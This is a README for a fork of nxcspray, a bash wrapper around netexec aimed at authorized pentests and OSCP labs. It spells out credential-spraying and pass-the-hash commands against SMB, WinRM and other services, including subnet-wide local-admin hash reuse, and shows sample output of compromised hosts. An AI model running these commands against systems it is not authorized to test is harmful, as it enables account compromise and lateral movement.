# nxcspray (fork)

Simple bash script to spray known credentials against multiple services with [netexec](https://www.netexec.wiki/)

> 🙏 **Credits:** the original tool was written by **[NTHSec](https://github.com/NTHSec)** — this repo is a fork of [NTHSec/nxcspray](https://github.com/NTHSec/nxcspray). All credit for the original idea, script structure and usage examples goes to them.
>
> The upstream repo ships no license file (all rights reserved by default), so instead of opening a PR this fork keeps the original script structure and adds OSCP/pentest-oriented features on top. Original author: if you'd rather see this merged upstream, want changes here, or want anything removed — please open an issue.

## What this fork adds

| Flag | What it does |
|------|--------------|
| `--local-auth` | Sprays against each target's **local SAM** accounts (local admin reuse) |
| `--both-auth` | Tries **domain auth AND local auth** on every target — great for password attacks and lateral movement when you don't know if the credential is a domain or local account |
| `-H <hash>` | **NTLM hash / pass-the-hash** spraying (`LM:NTLM` or plain NTLM) |
| `-d <domain>` | Domain for authentication |
| `--nxc-args "..."` | Pass **any** netexec flag straight through (e.g. `--aesKey`, `--kdcHost`, `-k`, `--port`, `--ufail-limit` ...) so the wrapper is never missing a flag again |
| `--stop-on-success` | Stops the whole spray after the first valid hit — less noise, less lockout risk |

Beyond the flags, the output is cleaned up for real engagements:

- **colored output** (auto-disabled when piped/redirected or when [`NO_COLOR`](https://no-color.org) is set — logs stay clean)
- **progress counters** — every attempt is labelled `[i/N]` and shows its auth mode
- **hit summary** — at the end (or on `Ctrl-C`) every hit is collected in one place
- **exit codes you can script against** — `0` if at least one valid credential was found, `1` otherwise

Everything the original tool does is unchanged — the fork only adds options.

## Installation

Clone this repo or download the script directly.

Add the script to `/usr/local/bin/` to execute it from anywhere on your machine, or use it in a local directory of your choice.
```
sudo mv ~/Downloads/nxcspray /usr/local/bin
chmod +x /usr/local/bin/nxcspray
```

## Usage
```
└─$ nxcspray -h
```

### Spray a known credential (original behaviour)
```
nxcspray smb,winrm targets.txt -u e.hills -p 'Il0vemyj0b2025!'
```
<img width="1249" height="172" alt="image" src="https://github.com/user-attachments/assets/1d782a78-1e65-4483-8722-b602c1c1b774" />

```
nxcspray all 10.1.45.200 -u e.hills -p 'Il0vemyj0b2025!'
```
<img width="1315" height="365" alt="image" src="https://github.com/user-attachments/assets/65453924-98c5-44c1-975c-bfb40968ef88" />

### Try BOTH domain and local auth (`--both-auth`)
```
nxcspray all targets.txt -u svc_backup -p 'Passw0rd!' --both-auth -d corp.local
```
Each target is hit twice — once as a domain login, once against the local SAM — and every attempt is labelled `[domain auth]` / `[local auth]` so you can see exactly where the credential worked.

### Local admin / lateral movement with a hash
```
# pass-the-hash against local accounts on a subnet
nxcspray smb 10.10.10.0/24 -u administrator -H '13b29964cc2480b4ef454c59562e675c' --local-auth

# try the same hash as both a domain and a local credential
nxcspray smb 10.10.10.0/24 -u administrator -H 'aad3b435b51404eeaad3b435b51404ee:13b29964cc2480b4ef454c59562e675c' --both-auth
```

### Kerberos, AES keys and anything else via passthrough
```
nxcspray smb targets.txt -u bob -p 'Passw0rd!' --nxc-args "--aesKey <key> --kdcHost dc01.corp.local"
nxcspray winrm targets.txt -u bob -p 'Passw0rd!' --nxc-args "--port 5986"
```

### User / password lists
netexec accepts files natively for `-u` / `-p`, so this works too:
```
nxcspray smb targets.txt -u users.txt -p passwords.txt --both-auth
```

### Stop at the first hit
```
nxcspray all targets.txt -u bob -p 'Passw0rd!' --both-auth --stop-on-success
```

## Output example

Every attempt shows its progress and auth mode, and the run ends with a summary you can paste straight into your report:
```
└─$ nxcspray smb,winrm targets.txt -u localadmin -p 'Passw0rd!' --both-auth

[+] Spraying protocol: smb (2 target(s) x 2 mode(s) = 4 attempt(s))
    -> [1/2] 10.10.10.10 [domain auth]
    -> [1/2] 10.10.10.10 [local auth]
    -> [2/2] 10.10.10.20 [domain auth]
SMB         10.10.10.20    445    HOST02    [+] HOST02\localadmin:Passw0rd! (Pwn3d!)
[+] HIT on 10.10.10.20 via smb (domain auth)
    ...

================ nxcspray summary ================
  attempts : 8
  hits      : 4
  smb    10.10.10.20          localadmin      (domain auth)
  smb    10.10.10.20          localadmin      (local auth)
  winrm  10.10.10.20          localadmin      (domain auth)
  winrm  10.10.10.20          localadmin      (local auth)
===================================================
```

Notes:
- Piping works: `nxcspray ... | tee evidence.log` — colors are stripped automatically so your log file stays clean (or set `NO_COLOR` yourself, per [no-color.org](https://no-color.org)).
- A hit is a netexec `[+]` status line. If you add enumeration flags via `--nxc-args` (e.g. `--sam`, `--shares`), those also print `[+]` lines and will be counted — keep sprays and enumeration as separate commands for clean results.
- Targets can be an IP, hostname, CIDR, comma-separated list, or a file (one per line; CRLF tolerated).

## Protocol support notes

The wrapper checks each protocol against netexec's own capabilities and skips what can't run, so you never get `unrecognized arguments` errors:

| | smb | ldap | winrm | rdp | mssql | ssh |
|---|---|---|---|---|---|---|
| `--local-auth` | ✔ | skipped | ✔ | ✔ | ✔ | skipped |
| `-H <hash>` | ✔ | ✔ | ✔ | ✔ | ✔ | skipped |
| `-d <domain>` | ✔ | ✔ | ✔ | ✔ | ✔ | not used |

## Lockout warning

Credential spraying can lock accounts. Prefer `--stop-on-success` and pass netexec's failure limits through:
```
nxcspray smb targets.txt -u users.txt -p 'Winter2026!' --both-auth --stop-on-success --nxc-args "--ufail-limit 3 --gfail-limit 10"
```

## Credits

- Original nxcspray: **NTHSec** — https://github.com/NTHSec/nxcspray
- Powered by [netexec](https://github.com/Pennyw0rth/NetExec) and its authors

## Legal

Only use this tool against systems you are explicitly authorized to test — labs, exam ranges (OSCP etc.), or engagements with written permission.
